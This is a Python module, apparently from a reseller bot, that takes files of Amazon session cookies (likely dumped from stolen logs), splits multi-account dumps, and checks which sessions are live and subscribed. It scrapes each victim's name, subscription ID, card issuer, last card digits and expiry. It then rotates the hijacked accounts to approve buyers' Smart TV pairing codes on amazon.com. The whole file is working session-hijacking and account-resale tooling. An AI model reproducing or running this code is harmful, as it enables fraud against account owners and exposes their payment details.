# handlers/primevideo/engine.py
# ============================================================
# Engine Prime Video — SÓ ATIVAÇÃO
# ============================================================
# - Valida cookies (Amazon)
# - Rotator com 2 filas (global + BR)
# - Divide arquivos multi-conta automaticamente
# - Ativa código TV (Smart TV)
# - Retorna dict {"success": True/False, ...}
#
# ⚠️ NÃO cobra saldo, NÃO conhece usuário, NÃO grava histórico.
# ============================================================

import os
import re
import json
import shutil
import threading
import time
import requests
from pathlib import Path
from datetime import datetime
from threading import Lock
from typing import Dict, List, Optional, Tuple
from urllib.parse import urlparse, parse_qs

from config import (
    COOKIES_PRIME_DIR as COOKIE_DIR,
    COOKIES_INVALID_DIR as INVALID_DIR,
    COOKIES_REMOVED_DIR as REMOVED_DIR,
    DATA_DIR,
)

# ============ ARQUIVOS ============
PRIME_JSON = DATA_DIR / "primevideo_cookies.json"
PRIME_JSON_BR = DATA_DIR / "primevideo_cookies_br.json"

REQUEST_TIMEOUT = 30

AMZ_CBL_URL = "https://www.amazon.com/a/code"
PV_BROWSER_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/128.0.0.0 Safari/537.36"
)
DEF_HDRS = {
    "User-Agent": PV_BROWSER_UA,
    "Accept-Language": "en-US,en;q=0.9",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

for d in [COOKIE_DIR, DATA_DIR, INVALID_DIR, REMOVED_DIR]:
    d.mkdir(parents=True, exist_ok=True)


# ============================================================
# UTILITÁRIOS
# ============================================================

def safe_print(text):
    try:
        print(text)
    except UnicodeEncodeError:
        print("[Caractere não suportado]")


# ============================================================
# PARSER DE COOKIE
# ============================================================

def normalize_to_netscape(raw_input: str) -> str:
    """Normaliza JSON, 'k=v; k=v' ou Netscape para formato Netscape."""
    if not raw_input:
        return ""
    s = raw_input.strip()

    # JSON
    if s.startswith("[") and s.endswith("]"):
        try:
            arr = json.loads(s)
            lines = ["# Netscape HTTP Cookie File"]
            for c in arr:
                dom = c.get("domain", ".amazon.com")
                pfx = "#HttpOnly_" if c.get("httpOnly") and not dom.startswith("#HttpOnly_") else ""
                secure = "TRUE" if c.get("secure") else "FALSE"
                exp = int(c.get("expirationDate", 0))
                lines.append(
                    f"{pfx}{dom}\tTRUE\t{c.get('path', '/')}\t{secure}\t"
                    f"{exp}\t{c.get('name', '')}\t{c.get('value', '')}"
                )
            return "\n".join(lines)
        except Exception:
            pass

    # "k=v; k=v"
    if "=" in s and "\t" not in s:
        return "# Netscape HTTP Cookie File\n" + "\n".join(
            f".amazon.com\tTRUE\t/\tFALSE\t0\t{p.split('=', 1)[0].strip()}\t{p.split('=', 1)[1].strip()}"
            for p in s.split(";") if "=" in p
        )

    # Netscape
    ck_lines = ["# Netscape HTTP Cookie File"]
    for line in s.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck_lines.append(line)

    return "\n".join(ck_lines) if len(ck_lines) > 1 else s


def parse_netscape_cookies(raw_cookie_text: str) -> dict:
    ck = {}
    for line in (raw_cookie_text or "").splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
    return ck


def build_amazon_cookie_header(cookies_dict: dict) -> str:
    pairs = []
    for k, v in cookies_dict.items():
        ak = re.sub(r"-main-av$", "-main", k)
        pairs.append(f"{ak}={v}")
        if ak != k:
            pairs.append(f"{k}={v}")
    return "; ".join(pairs)


def build_prime_cookie_header(cookies_dict: dict) -> str:
    return "; ".join(f"{k}={v}" for k, v in cookies_dict.items())


# ============================================================
# DIVISÃO DE ARQUIVO MULTI-CONTA
# ============================================================

def split_prime_accounts(content: str) -> List[str]:
    """
    Divide arquivo com múltiplas contas em blocos.
    Estratégia:
    1. Separador "# Channel:" / "# Bot:"
    2. Múltiplos "at-main-av"
    """
    if not content:
        return []

    # Estratégia 1
    if re.search(r'^#\s*(?:Channel|Bot)\s*:', content, re.MULTILINE):
        parts = re.split(r'(?=^#\s*(?:Channel|Bot)\s*:)', content, flags=re.MULTILINE)
        parts = [p.strip() for p in parts if p.strip()]
        blocks = [p for p in parts if re.search(r'\bat-main-av\b', p) or re.search(r'\bsession-token\b', p)]
        if blocks:
            return blocks

    # Estratégia 2
    at_matches = list(re.finditer(r'^\S+\t\S+\t\S+\t\S+\t\S+\tat-main-av\t', content, re.MULTILINE))
    if len(at_matches) <= 1:
        return [content.strip()] if content.strip() else []

    blocks = []
    for i, m in enumerate(at_matches):
        start = m.start()
        end = at_matches[i + 1].start() if i + 1 < len(at_matches) else len(content)
        block = content[start:end].strip()
        if block:
            blocks.append(block)

    return blocks


def save_account_block(block: str, base_name: str, index: int) -> Optional[Path]:
    try:
        base_no_ext = base_name.rsplit('.', 1)[0] if '.' in base_name else base_name
        safe_base = re.sub(r'[^\w\-]', '_', base_no_ext)[:60]
        filename = f"{safe_base}_{index:03d}.txt"
        file_path = COOKIE_DIR / filename

        content_to_write = block
        if "# Netscape HTTP Cookie File" not in content_to_write:
            content_to_write = "# Netscape HTTP Cookie File\n" + content_to_write

        with open(file_path, 'w', encoding='utf-8') as f:
            f.write(content_to_write)

        return file_path
    except Exception as e:
        safe_print(f"❌ Erro ao salvar bloco {index}: {e}")
        return None


# ============================================================
# VALIDAÇÃO DA CONTA
# ============================================================

def validate_session(cookies_dict: dict) -> dict:
    if not any(k in cookies_dict for k in ("at-main", "at-main-av", "session-token")):
        return {"valid": False, "expired": True, "error": "Missing essential cookies"}

    try:
        r = requests.get(
            AMZ_CBL_URL,
            headers={**DEF_HDRS, "Cookie": build_amazon_cookie_header(cookies_dict)},
            allow_redirects=False,
            timeout=10,
        )

        if r.status_code == 200 and (
            "cbl-input-code-form" in r.text or "cbl-registration-field" in r.text
        ):
            return {"valid": True, "expired": False}

        if r.status_code in (301, 302, 307) and "signin" in r.headers.get("Location", ""):
            return {"valid": False, "expired": True, "error": "Session expired"}

        return {"valid": False, "expired": False, "error": f"HTTP {r.status_code}"}
    except Exception as e:
        return {"valid": False, "expired": False, "error": str(e)}


def fetch_subscription_details(cookies_dict: dict) -> dict:
    lc = cookies_dict.get("lc-main-av") or cookies_dict.get("lc-main") or "en_US"
    info = {
        "valid": False,
        "plan": "Prime Video",
        "country": lc.split("_")[-1].upper() if "_" in lc else "US",
        "account_name": None,
        "payment_method": None,
        "card_bank": None,
        "subscription_id": None,
        "profiles": None,
        "ubid": cookies_dict.get("ubid-main-av") or cookies_dict.get("ubid-main") or "Unknown",
        "is_subscribed": False,
    }
    try:
        r = requests.get(
            "https://www.primevideo.com/settings/your-account",
            headers={**DEF_HDRS, "Cookie": build_prime_cookie_header(cookies_dict)},
            allow_redirects=False,
            timeout=12,
        )

        if r.status_code in (301, 302, 303, 307, 308) and "/region/" in r.headers.get("Location", ""):
            loc = r.headers.get("Location", "")
            r = requests.get(
                loc if loc.startswith("http") else f"https://www.primevideo.com{loc}",
                headers={**DEF_HDRS, "Cookie": build_prime_cookie_header(cookies_dict)},
                allow_redirects=False,
                timeout=12,
            )

        if r.status_code == 200:
            t = r.text
            info["valid"] = True

            c_m = re.search(r'"recordTerritory":\s*"([^"]+)"', t)
            plan_m = re.search(r'"header":\s*\{\s*"title":\s*\{[^}]*"string":\s*"([^"]+)"', t)
            sub_m = re.search(r'subscriptionId=([A-Z0-9]+)', t)
            bank_m = re.search(
                r'"name":\s*\{\s*"dvString":\s*\{\s*"attrs":\s*\{\},\s*"string":\s*"([^"]+)"',
                t,
            )

            if c_m:
                info["country"] = c_m.group(1).upper()
            if bank_m:
                info["card_bank"] = bank_m.group(1)
            if sub_m:
                info["subscription_id"] = sub_m.group(1)

            info["plan"] = plan_m.group(1) if plan_m else (
                "Amazon Prime" if "Amazon Prime" in t else "Prime Video"
            )

            card_m = re.search(
                r'"paymentMethodNumber":\s*\{\s*"prefix":\s*"([^"]*)",\s*"lastDigits":\s*"([^"]*)"\s*\}',
                t,
            )
            hdr_m = re.search(r'"paymentMethodHeader":\s*"([^"]+)"', t)
            exp_m = re.search(
                r'"paymentMethodExpirationDate":\s*\{\s*"year":\s*(\d+),\s*"month":\s*(\d+)\s*\}',
                t,
            )

            if card_m:
                info["payment_method"] = (
                    f"{hdr_m.group(1) if hdr_m else 'Card'} •••• {card_m.group(2)}"
                    f"{f' (Exp: {exp_m.group(2)}/{exp_m.group(1)})' if exp_m else ''}"
                )
            else:
                sc = re.search(r'(?:se terminant par|ending in|terminada en)\s*(\d+)', t, re.I)
                if sc:
                    info["payment_method"] = f"Card •••• {sc.group(1)}"

            profs = re.findall(r'"profileName":\s*"([^"]+)"', t) + re.findall(
                r'data-testid="pv-nav-change-profile-[^"]*"\s+aria-label="([^"]+)"', t
            )
            if profs:
                info["profiles"] = ", ".join(dict.fromkeys(profs))

            nm = re.search(r'"customerName":\s*"([^"]+)"', t) or re.search(
                r'(?:Bienvenido|Bienvenue|Hello|Hola|Hallo|Welcome)[,\s]+([A-Za-z0-9\s]{2,30})',
                t,
            )
            if nm:
                info["account_name"] = nm.group(1).strip()

            info["is_subscribed"] = bool(info["subscription_id"] or info["payment_method"])
        else:
            info["valid"] = True
    except Exception:
        pass

    return info


# ============================================================
# ATIVAÇÃO SMART TV
# ============================================================

def pair_smart_tv(cookies_dict: dict, tv_code: str) -> dict:
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper().strip()
    if len(code) != 6:
        return {"success": False, "error": "invalid_code"}

    s = requests.Session()
    ck_hdr = build_amazon_cookie_header(cookies_dict)
    hdrs = {**DEF_HDRS, "Cookie": ck_hdr}

    try:
        r = s.get(AMZ_CBL_URL, headers=hdrs, allow_redirects=False, timeout=10)
    except Exception as e:
        return {"success": False, "error": f"connection_error"}

    if r.status_code in (301, 302) and "signin" in r.headers.get("Location", ""):
        return {"success": False, "error": "session_expired"}

    if r.status_code != 200:
        return {"success": False, "error": f"http_{r.status_code}"}

    csrf_m = re.search(r"name=['\"]csrfToken['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    if not csrf_m:
        return {"success": False, "error": "csrf_missing"}

    lang_m = re.search(r"name=['\"]language['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)

    for k, v in s.cookies.get_dict().items():
        ck_hdr += f"; {k}={v}"

    post_hdrs = {
        **hdrs,
        "Cookie": ck_hdr,
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://www.amazon.com",
        "Referer": AMZ_CBL_URL,
    }

    try:
        pr = s.post(
            AMZ_CBL_URL,
            data={
                "csrfToken": csrf_m.group(1),
                "cbl-code": code,
                "language": lang_m.group(1) if lang_m else "en_US",
            },
            headers=post_hdrs,
            allow_redirects=False,
            timeout=12,
        )
    except Exception:
        return {"success": False, "error": "submit_error"}

    loc = pr.headers.get("Location", "")
    st = parse_qs(urlparse(loc).query).get("cbl-status", [""])[0]

    if any(k in loc or k in st for k in ("success", "successfully_authorized")):
        return {"success": True, "device": "Smart TV"}

    if "/a/code/info" in loc:
        try:
            ir = s.get(
                loc if loc.startswith("http") else f"https://www.amazon.com{loc}",
                headers=hdrs,
                timeout=10,
            )
            dev_m = re.search(
                r'<div class="a-column a-span9 a-span-last">\s*([^<]+)\s*</div>',
                ir.text, re.I,
            )
            app_csrf = (
                re.search(r'name=[\'"]csrfToken[\'"]\s+value=[\'"]([^\'"]+)[\'"]', ir.text, re.I)
                or csrf_m
            ).group(1)

            ar = s.post(
                "https://www.amazon.com/a/code/info/approve",
                data={"cbl-code": code, "csrfToken": app_csrf},
                headers={**post_hdrs, "Referer": loc},
                allow_redirects=False,
                timeout=12,
            )
            aloc = ar.headers.get("Location", "")
            ast = parse_qs(urlparse(aloc).query).get("cbl-status", [""])[0]

            if any(k in aloc or k in ast for k in ("success", "successfully_authorized")) or ar.status_code == 200:
                return {"success": True, "device": dev_m.group(1).strip() if dev_m else "Smart TV"}
            return {"success": False, "error": "activation_rejected"}
        except Exception:
            return {"success": False, "error": "confirm_error"}

    if "invalid_code" in st or "invalid_code" in loc:
        return {"success": False, "error": "invalid_code"}

    if "/ap/signin" in loc:
        return {"success": False, "error": "session_expired"}

    if pr.status_code == 200 and any(k in pr.text for k in ("success", "Connected", "Connecté")):
        return {"success": True, "device": "Smart TV"}

    return {"success": False, "error": "unknown_error"}


# ============================================================
# ROTATOR — 2 FILAS
# ============================================================

class PrimeCookieRotator:
    def __init__(self):
        self.lock = Lock()
        self.cookies_global = []
        self.cookies_br = []
        self.current_index_global = 0
        self.current_index_br = 0
        self.stats = {
            'global': {'valid': 0, 'used': 0},
            'br': {'valid': 0, 'used': 0},
        }
        self.load_cookies()

    def load_cookies(self):
        # Global
        try:
            if PRIME_JSON.exists():
                with open(PRIME_JSON, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                    self.cookies_global = data.get('cookies', [])
                    self.current_index_global = data.get('current_index', 0)
                    self.stats['global']['valid'] = len(self.cookies_global)
                    safe_print(f"📊 Prime Global: {len(self.cookies_global)} contas")
        except Exception as e:
            safe_print(f"Erro ao carregar Prime Global: {e}")
            self.cookies_global = []

        # BR
        try:
            if PRIME_JSON_BR.exists():
                with open(PRIME_JSON_BR, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                    self.cookies_br = data.get('cookies', [])
                    self.current_index_br = data.get('current_index', 0)
                    self.stats['br']['valid'] = len(self.cookies_br)
                    safe_print(f"📊 Prime BR: {len(self.cookies_br)} contas")
        except Exception as e:
            safe_print(f"Erro ao carregar Prime BR: {e}")
            self.cookies_br = []

        self.migrate_br_cookies()

    def migrate_br_cookies(self):
        br_from_global = []
        non_br_global = []

        for c in self.cookies_global:
            country = (c.get('country_code') or c.get('country') or '').upper()
            is_br = (country == 'BR') or ('Brazil' in (c.get('country') or ''))

            if is_br:
                existing_names = {x.get('name') for x in self.cookies_br}
                if c.get('name') not in existing_names:
                    br_from_global.append(c)
            else:
                non_br_global.append(c)

        if br_from_global:
            safe_print(f"🔀 Migrando {len(br_from_global)} contas Prime BR...")
            self.cookies_br.extend(br_from_global)
            self.cookies_global = non_br_global
            self.stats['global']['valid'] = len(self.cookies_global)
            self.stats['br']['valid'] = len(self.cookies_br)
            self.save_global()
            self.save_br()

    def save_global(self):
        try:
            data_to_save = []
            for c in self.cookies_global:
                c_copy = c.copy()
                c_copy.pop('content', None)
                c_copy.pop('raw_cookie', None)
                data_to_save.append(c_copy)
            with open(PRIME_JSON, 'w', encoding='utf-8') as f:
                json.dump({
                    'cookies': data_to_save,
                    'current_index': self.current_index_global,
                    'last_update': datetime.now().isoformat()
                }, f, indent=2, ensure_ascii=False)
        except Exception as e:
            safe_print(f"Erro ao salvar Prime Global: {e}")

    def save_br(self):
        try:
            data_to_save = []
            for c in self.cookies_br:
                c_copy = c.copy()
                c_copy.pop('content', None)
                c_copy.pop('raw_cookie', None)
                data_to_save.append(c_copy)
            with open(PRIME_JSON_BR, 'w', encoding='utf-8') as f:
                json.dump({
                    'cookies': data_to_save,
                    'current_index': self.current_index_br,
                    'last_update': datetime.now().isoformat()
                }, f, indent=2, ensure_ascii=False)
        except Exception as e:
            safe_print(f"Erro ao salvar Prime BR: {e}")

    def add_valid_cookie(self, cookie_file, raw_cookie, email, country,
                         country_code='', subscription_id=None, payment_method=None,
                         plan="Prime Video"):
        with self.lock:
            for existing in self.cookies_global + self.cookies_br:
                if existing.get('file') == str(cookie_file):
                    return
                if subscription_id and existing.get('subscription_id') == subscription_id:
                    return

            is_br = (country_code.upper() == 'BR') or ('Brazil' in country)

            cookie_data = {
                'file': str(cookie_file),
                'name': cookie_file.name,
                'email': email,
                'country': country,
                'country_code': country_code.upper() if country_code else '',
                'plan': plan,
                'subscription_id': subscription_id,
                'payment_method': payment_method,
                'first_seen': datetime.now().isoformat(),
                'times_used': 0,
                'last_used': None,
            }

            if is_br:
                self.cookies_br.append(cookie_data)
                self.stats['br']['valid'] = len(self.cookies_br)
                self.save_br()
            else:
                self.cookies_global.append(cookie_data)
                self.stats['global']['valid'] = len(self.cookies_global)
                self.save_global()

    def _get_next(self, cookies_list, current_index, save_func):
        if not cookies_list:
            return None, current_index

        valid = [c for c in cookies_list if Path(c['file']).exists()]
        if len(valid) != len(cookies_list):
            cookies_list[:] = valid
            save_func()

        if not cookies_list:
            return None, 0

        idx = current_index if current_index < len(cookies_list) else 0
        chosen = cookies_list[idx]
        new_idx = (idx + 1) % len(cookies_list)

        chosen['times_used'] = chosen.get('times_used', 0) + 1
        chosen['last_used'] = datetime.now().isoformat()

        return chosen, new_idx

    def get_next_cookie(self, mode='global'):
        with self.lock:
            if mode == 'br':
                chosen, self.current_index_br = self._get_next(
                    self.cookies_br, self.current_index_br, self.save_br
                )
                if chosen:
                    self.cookies_br = [c for c in self.cookies_br if Path(c['file']).exists()]
                    self.stats['br']['valid'] = len(self.cookies_br)
                    self.stats['br']['used'] += 1
                    self.save_br()
                return chosen
            else:
                chosen, self.current_index_global = self._get_next(
                    self.cookies_global, self.current_index_global, self.save_global
                )
                if chosen:
                    self.cookies_global = [c for c in self.cookies_global if Path(c['file']).exists()]
                    self.stats['global']['valid'] = len(self.cookies_global)
                    self.stats['global']['used'] += 1
                    self.save_global()
                return chosen

    def remove_cookie(self, cookie_name):
        with self.lock:
            self.cookies_global = [c for c in self.cookies_global if c['name'] != cookie_name]
            self.stats['global']['valid'] = len(self.cookies_global)
            self.save_global()

            self.cookies_br = [c for c in self.cookies_br if c['name'] != cookie_name]
            self.stats['br']['valid'] = len(self.cookies_br)
            self.save_br()

    def get_stats(self):
        return {
            'total_valid': self.stats['global']['valid'] + self.stats['br']['valid'],
            'global': {
                'valid': self.stats['global']['valid'],
                'used': self.stats['global']['used'],
            },
            'br': {
                'valid': self.stats['br']['valid'],
                'used': self.stats['br']['used'],
            },
        }


# ============================================================
# INSTÂNCIA
# ============================================================

try:
    prime_rotator = PrimeCookieRotator()
    safe_print("✅ Prime CookieRotator inicializado!")
except Exception as e:
    safe_print(f"❌ Erro ao inicializar Prime CookieRotator: {e}")
    prime_rotator = None


# ============================================================
# ARQUIVOS
# ============================================================

def get_cookie_files():
    if not COOKIE_DIR.exists():
        return []
    return [f for f in COOKIE_DIR.iterdir() if f.is_file() and f.suffix in ('.txt', '.json')]


def read_cookie_file(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
            cookies = parse_netscape_cookies(normalize_to_netscape(content))
            if cookies and any(k in cookies for k in ("at-main", "at-main-av", "session-token")):
                return cookies, content
            return None, "Cookies essenciais não encontrados"
    except Exception as e:
        return None, str(e)


def remove_invalid_cookie(cookie_file, reason):
    try:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        safe_reason = re.sub(r'[^a-zA-Z0-9]', '_', reason)[:30]
        new_name = f"{timestamp}_{safe_reason}_{cookie_file.name}"
        destino = REMOVED_DIR / new_name
        shutil.move(str(cookie_file), str(destino))
        if prime_rotator:
            prime_rotator.remove_cookie(cookie_file.name)
        return True
    except Exception:
        try:
            cookie_file.unlink()
        except Exception:
            pass
        return False


# ============================================================
# SCAN
# ============================================================

def scan_and_update_valid_cookies():
    safe_print("🔍 Scan Prime Video iniciado...")
    cookie_files = get_cookie_files()
    safe_print(f"📁 Encontrados {len(cookie_files)} arquivos")

    stats = {'valid': 0, 'valid_br': 0, 'non_sub': 0, 'invalid': 0, 'expired': 0, 'split': 0}

    # ============ FASE 1: DIVIDIR ARQUIVOS MULTI-CONTA ============
    for cookie_file in list(cookie_files):
        if not prime_rotator:
            break

        existing = next(
            (c for c in prime_rotator.cookies_global + prime_rotator.cookies_br
             if c['name'] == cookie_file.name),
            None
        )
        if existing:
            continue

        try:
            with open(cookie_file, 'r', encoding='utf-8', errors='ignore') as f:
                content = f.read()
        except Exception:
            continue

        blocks = split_prime_accounts(content)
        if len(blocks) <= 1:
            continue

        safe_print(f"🔪 Dividindo {cookie_file.name} em {len(blocks)} contas...")

        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            backup_name = f"ORIGINAL_{timestamp}_{cookie_file.name}"
            shutil.move(str(cookie_file), str(REMOVED_DIR / backup_name))
        except Exception:
            pass

        for i, block in enumerate(blocks, 1):
            saved_path = save_account_block(block, cookie_file.name, i)
            if saved_path:
                stats['split'] += 1

    # ============ FASE 2: VALIDAR ============
    cookie_files = get_cookie_files()

    for cookie_file in cookie_files:
        if not prime_rotator:
            break

        existing = next(
            (c for c in prime_rotator.cookies_global + prime_rotator.cookies_br
             if c['name'] == cookie_file.name),
            None
        )
        if existing:
            continue

        cookies_dict, error = read_cookie_file(cookie_file)
        if not cookies_dict:
            remove_invalid_cookie(cookie_file, error or "invalid")
            stats['invalid'] += 1
            continue

        chk = validate_session(cookies_dict)
        if not chk['valid']:
            remove_invalid_cookie(cookie_file, chk.get('error', 'invalid'))
            stats['expired'] += 1
            continue

        det = fetch_subscription_details(cookies_dict)

        if not det.get('is_subscribed'):
            remove_invalid_cookie(cookie_file, "Sem assinatura ativa")
            stats['non_sub'] += 1
            continue

        country = det.get('country', 'US')
        plan = det.get('plan', 'Prime Video')
        sub_id = det.get('subscription_id')
        payment = det.get('payment_method')

        prime_rotator.add_valid_cookie(
            cookie_file=cookie_file,
            raw_cookie="",
            email=det.get('account_name') or sub_id or cookie_file.name,
            country=country,
            country_code=country,
            subscription_id=sub_id,
            payment_method=payment,
            plan=plan,
        )

        if country.upper() == 'BR':
            stats['valid_br'] += 1
        else:
            stats['valid'] += 1

    if prime_rotator:
        s = prime_rotator.get_stats()
        safe_print(f"📊 Scan Prime: 🌍 {s['global']['valid']} | 🇧🇷 {s['br']['valid']}")


# ============================================================
# ⭐ FUNÇÃO PÚBLICA DE ATIVAÇÃO
# ============================================================

def activate_prime(tv_code: str, mode: str = 'global') -> Dict:
    """
    Ativa código na próxima conta Prime Video.

    Args:
        tv_code: código de 6 dígitos
        mode: 'global' ou 'br'

    Retorna:
        Sucesso:
          {
            "success": True,
            "email": "user@amazon.com",
            "country": "Brazil 🇧🇷",
            "country_code": "BR",
            "plan": "Amazon Prime",
            "cookie_name": "prime_001.txt",
            "device": "Smart TV"
          }
    """
    try:
        if not prime_rotator:
            return {"success": False, "error": "sistema_offline"}

        if not tv_code or not str(tv_code).strip():
            return {"success": False, "error": "invalid_code"}

        selected = prime_rotator.get_next_cookie(mode=mode)
        if not selected:
            return {
                "success": False,
                "error": "sem_contas",
                "message": f"Nenhuma conta {'BR' if mode == 'br' else 'Global'} disponível",
            }

        cookie_file = Path(selected['file'])
        if not cookie_file.exists():
            prime_rotator.remove_cookie(selected['name'])
            return {"success": False, "error": "sem_contas"}

        cookies_dict, content = read_cookie_file(cookie_file)
        if not cookies_dict:
            prime_rotator.remove_cookie(selected['name'])
            return {"success": False, "error": "cookie_invalido"}

        # Revalida
        chk = validate_session(cookies_dict)
        if not chk['valid']:
            prime_rotator.remove_cookie(selected['name'])
            remove_invalid_cookie(cookie_file, chk.get('error', 'expired'))
            return {"success": False, "error": "conta_inativa"}

        det = fetch_subscription_details(cookies_dict)
        country = det.get('country', 'US')

        if mode == 'br' and country.upper() != 'BR':
            prime_rotator.remove_cookie(selected['name'])
            return {"success": False, "error": "conta_nao_br"}

        # Ativa
        result = pair_smart_tv(cookies_dict, tv_code)

        if result.get('success'):
            return {
                "success": True,
                "email": det.get('account_name') or selected.get('name'),
                "country": country,
                "country_code": country,
                "plan": det.get('plan', 'Prime Video'),
                "device": result.get('device', 'Smart TV'),
                "cookie_name": selected['name'],
            }

        # Erro
        err = result.get('error', 'unknown_error')
        if 'expired' in str(err).lower() or 'session' in str(err).lower():
            prime_rotator.remove_cookie(selected['name'])
            remove_invalid_cookie(cookie_file, err)

        return {"success": False, "error": err}

    except Exception as e:
        safe_print(f"❌ Erro activate_prime: {e}")
        return {"success": False, "error": f"excecao: {str(e)[:80]}"}


# ============================================================
# BACKGROUND CHECKER
# ============================================================

def start_background_checker():
    def _checker():
        time.sleep(3)
        try:
            safe_print("🔄 Verificação Prime em background...")
            scan_and_update_valid_cookies()
        except Exception as e:
            safe_print(f"❌ Erro no scan Prime: {e}")

    threading.Thread(target=_checker, daemon=True).start()


start_background_checker()